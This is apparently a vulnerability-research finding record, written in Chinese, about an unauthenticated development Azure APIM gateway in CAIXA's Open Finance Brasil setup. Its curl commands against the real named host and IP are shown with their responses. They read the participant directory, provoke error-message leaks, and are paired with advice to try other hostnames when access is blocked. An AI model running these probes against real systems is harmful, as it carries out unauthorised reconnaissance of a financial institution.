# CAIXA Open Finance 开发 APIM 匿名读取参与者目录（apim-ob-dev.azure-api.net）

## 一句话
Open Finance Brasil 参与方生产前端 bundle 硬编码了 dev/homolog 的 Azure APIM 主机；该 APIM 产品未启用订阅键鉴权，
匿名即可下载参与者注册表业务 JSON，并在参数校验失败时回吐未解析的 Spring 校验占位符。

## 前置条件
- 目标为 Open Finance Brasil（BCB 规范）参与方，路径形态 `/open-banking/<api>/<version>/...`。
- 能从前端 bundle 提取 APIM basePath（`consentimento.openbanking.<org>` 等 SPA 的 main/chunk）。
- APIM 主机 443 可达（Azure 全球边缘，实测 A=20.201.91.151）。
- 零凭据：不需要 `Ocp-Apim-Subscription-Key`、不需要 Authorization / Cookie。
- 本机若挂系统代理或 fake-ip：`curl --noproxy '*'`，并优先 `--resolve <HOST>:443:<EDGE_IP>` 钉边缘。

## 1) 从 bundle 提取主机（不要猜）
```bash
curl -sS --noproxy '*' https://consentimento.openbanking.<org>/ \
  | grep -oE 'https://[a-z0-9.-]*ob-(dev|hml|homolog)[a-z0-9.-]*\.azure-api\.net' | sort -u
dig +short apim-ob-dev.azure-api.net
# 实测: 20.201.91.151
```

## 2) 一击定判：参与者注册表匿名读取
```bash
H=apim-ob-dev.azure-api.net
IP=20.201.91.151

curl -sk -D- --noproxy '*' --resolve $H:443:$IP -A 'curl/7.81.0' \
  "https://$H/open-banking/site/consents/receptor/v2/participantes?page=1&page-size=10" -o p.json
```
实测回显：
```
HTTP/1.1 200 OK
Content-Type: application/json
{"participants":[{"OrganisationId":"18a5f8fd-...","OrganisationName":"...",
  "AuthorisationServers":[{"CustomerFriendlyName":"...","AuthorisationServerId":"565b9ed6-..."}]}, ...],
 "links":{"self":"https://cert-api-ob-dev.azure-api.net/..."},"meta":{...}}
```
大小：page-size=10 → 5647B；不带 page 时 37024B / 25 条。

判据（缺一不可）：
1. 状态 200；
2. Content-Type 为 application/json 且 `json.load` 可解析；
3. body 含 `participants[].OrganisationId` / `AuthorisationServers[].AuthorisationServerId`；
4. `links.self` 指向 `cert-api-ob-*`（说明是注册表镜像的实现，不是静态页）。

## 3) 必做阴性对照：业务端点仍有 Bearer 门禁
```bash
curl -sk -D- --noproxy '*' --resolve $H:443:$IP \
  "https://$H/open-banking/site/consents/transmissor/v2/lista-pendente"
```
```
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer {token}
```
→ 匿名可读面仅限目录类端点，未取得客户数据。这一条决定了定级为 low。

## 4) Spring 校验消息占位符未解析（CWE-209）
```bash
curl -sk --noproxy '*' --resolve $H:443:$IP \
  "https://$H/open-banking/site/consents/receptor/v2/receptor/contagem-resources/1"
```
```
HTTP/1.1 400
{"errors":[{"code":"400","detail":"{javax.validation.constraints.Pattern.message}"}],"meta":{...}}
```
后端 MessageSource 缺资源包，未解析占位符直接外泄，可用于指纹识别（Spring Validator + 自定义错误 envelope）。

## 5) 后端异常 id 回吐（无数据）
```bash
curl -sk --noproxy '*' --resolve $H:443:$IP \
  "https://$H/open-banking/customers/v2/personal/identifications?cpf=<11位合法格式>"
```
```
HTTP/1.1 500
{"details":"Error id 9b7fee2f-9ca1-4204-826d-b37f4be30882-2","stack":""}
```
仅异常 id，无堆栈、无数据；可作为后端指纹与工单关联线索。

## 判据汇总
| 请求 | 期望 | 含义 |
|---|---|---|
| `/site/consents/receptor/v2/participantes` | 200 + participants JSON | APIM 未校验订阅键 |
| `/site/consents/transmissor/v2/lista-pendente` | 401 Bearer | 业务面仍有门禁（对照） |
| `/site/consents/receptor/v2/receptor/contagem-resources/1` | 400 + `{javax.validation...message}` | Spring 校验消息未解析 |
| `/customers/v2/personal/identifications` | 500 + Error id | 后端异常 id 回吐 |

## 失败/误判排查
- **假 200**：本机代理、代理池、fake-ip 全家桶。必须 `--noproxy '*'`；Python 用 `requests(trust_env=False)`；再不行 `--resolve` 钉 IP。判 200 时永远加「Content-Type + JSON 可解析 + 业务字段」三重校验。
- **401 无 body**：该 APIM 产品启用了订阅键鉴权 → 换主机名（`apim-ob`、`cert-api-ob`、`-hml`、`-h` 后缀变体）或换环境。
- **DNS 失效**：dev 环境会下线；重新从最新 bundle 提取（构建 hash 会变），不要用旧域名硬打。
- **404 但主机通**：Open Finance 各阶段版本路径不同，按 `/open-banking/site/consents/{receptor,transmissor}/v2/` 逐个试。
- **别越界声称**：参与者目录是 BCB 公开注册表，不含自然人 PII；拿到目录不等于数据泄露，升级点止于业务端点 Bearer 401。

## 影响与定级
- 开发/homolog APIM 暴露在公网，匿名可枚举机构集成元数据（OrganisationId / AuthorisationServerId / 品牌标识），可作为后续 Open Finance 攻击面测绘的输入。
- 同网关无 mTLS，仅 Bearer 保护业务面；dev 环境存在，生产是否同构需另验。
- 未取得客户数据 → low。

## 关联知识
- `openfinance-bcb-kong-admin-v2-metrics-unauth-endpoint-dump`（Kong 网关 admin/metrics 未授权，同为 Open Finance 规范网关）
- `open-finance-brasil-aspsp-匿名-admin-v2-metrics-泄露端点目录-业务面-tru`（Santander ASPSP）
- `azure-apim-api-unauth-missing-subscription-key-param-contrac`（Azure APIM 漏订阅键的通用判型手法：/status-* + Request-Context 头）

## 留痕
- finding_id=1589，verdict=verified，status=confirmed
- 原始响应：/opt/artex/data/tasks/31/i57708/responses/apim/ ，矩阵 apim_matrix.jsonl